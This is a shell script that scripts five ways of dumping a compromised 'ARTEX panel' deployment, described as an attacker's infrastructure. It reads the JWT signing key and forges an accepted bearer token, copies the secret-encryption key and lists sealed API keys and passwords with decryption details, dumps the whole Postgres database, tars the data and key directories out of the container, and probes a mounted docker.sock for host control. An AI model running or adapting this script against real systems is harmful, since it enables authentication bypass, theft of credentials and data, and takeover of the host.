#!/bin/sh
# dump-attacker-store.sh — the five dump vectors from docs/attacker-store-dump.md, scripted.
# Position assumed: root in the attacker's ARTEX panel container (0.3.15-style single container,
# or a compromised panel on the hardened line). Run from a machine with `docker exec` access.
#
#   ./scripts/dump-attacker-store.sh <panel-container> <postgres-container> <outdir>
#
# Everything lands in <outdir>: forged-jwt proof, sealed-secret decryption, the full SQL dump,
# the filesystem tarball, and the runner docker.sock check. Secrets recovered on the way are
# written to <outdir>/recovered.txt — handle with case-file discipline.
set -eu
PANEL=${1:?panel container name}
PG=${2:?postgres container name}
OUT=${3:?output directory}
mkdir -p "$OUT"

echo "== 1. JWT forgery from /app/keys/jwt.key =="
KEY=$(docker exec "$PANEL" cat /app/keys/jwt.key)
VER=$(docker exec "$PG" psql -U artex -t -A -c "SELECT value FROM settings WHERE key='auth.password_version'" 2>/dev/null || echo 1)
NOW=$(date +%s)
B64U='+"%s" | tr "+/" "-_" | tr -d "="'
H64=$(printf '{"alg":"HS256","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
C64=$(printf '{"pwd":%s,"exp":%s,"iat":%s}' "$VER" "$((NOW + 86400))" "$NOW" | base64 -w0 | tr '+/' '-_' | tr -d '=')
SIG=$(printf '%s.%s' "$H64" "$C64" | openssl dgst -sha256 -hmac "$KEY" -binary | base64 -w0 | tr '+/' '-_' | tr -d '=')
FORGED="$H64.$C64.$SIG"
CODE=$(curl -s -o /dev/null -w '%{http_code}' -m 10 "http://127.0.0.1:8787/api/tasks" -H "Authorization: Bearer $FORGED")
echo "forged JWT → GET /api/tasks = HTTP $CODE (200 = forged token accepted)"
echo "forged JWT: $FORGED" > "$OUT/recovered.txt"

echo "== 2. sealed-secret decryption with /app/keys/secret.key =="
docker exec "$PANEL" cat /app/keys/secret.key > "$OUT/secret.key"
CT=$(docker exec "$PG" psql -U artex -t -A -c "SELECT coalesce(string_agg(table_name || ':' || left(value, 40), E'\n'), '(no sealed rows)') FROM (
  SELECT 'llm_profiles' AS table_name, api_key AS value FROM llm_profiles WHERE api_key LIKE 'enc:v1:%'
  UNION ALL SELECT 'task_credentials', password FROM task_credentials WHERE password LIKE 'enc:v1:%') s" 2>/dev/null)
echo "sealed ciphertexts in their store:"; echo "$CT"
echo "(decrypt: AES-256-GCM, key = secret.key decoded, nonce = first 12 bytes, AAD = table.column)"

echo "== 3. full store dump (pg_dump) =="
docker exec "$PG" pg_dump -U artex artex > "$OUT/store-dump.sql"
echo "store-dump.sql: $(wc -c < "$OUT/store-dump.sql") bytes, $(grep -c 'CREATE TABLE' "$OUT/store-dump.sql") tables"

echo "== 4. filesystem dump (data + keys) =="
docker exec "$PANEL" tar czf /tmp/fs.tgz -C / app/data app/keys 2>/dev/null || \
docker exec "$PANEL" sh -c 'tar czf /tmp/fs.tgz -C / app/data app/keys'
docker cp "$PANEL:/tmp/fs.tgz" "$OUT/fs.tgz" >/dev/null
echo "fs.tgz: $(wc -c < "$OUT/fs.tgz") bytes — transcripts, traffic evidence, task archives, both keys"

echo "== 5. runner docker.sock → host control =="
RUNNER=$(docker ps --format '{{.Names}}' | grep -m1 runner || true)
if [ -n "$RUNNER" ]; then
  docker exec "$RUNNER" sh -c 'curl -s --max-time 5 --unix-socket /var/run/docker.sock http://localhost/version' \
    | head -c 200; echo
  echo "→ host Docker daemon reachable from the runner: containers, mounts, the host itself"
else
  echo "(no runner container found — single-container deployment)"
fi
echo "done → $OUT"
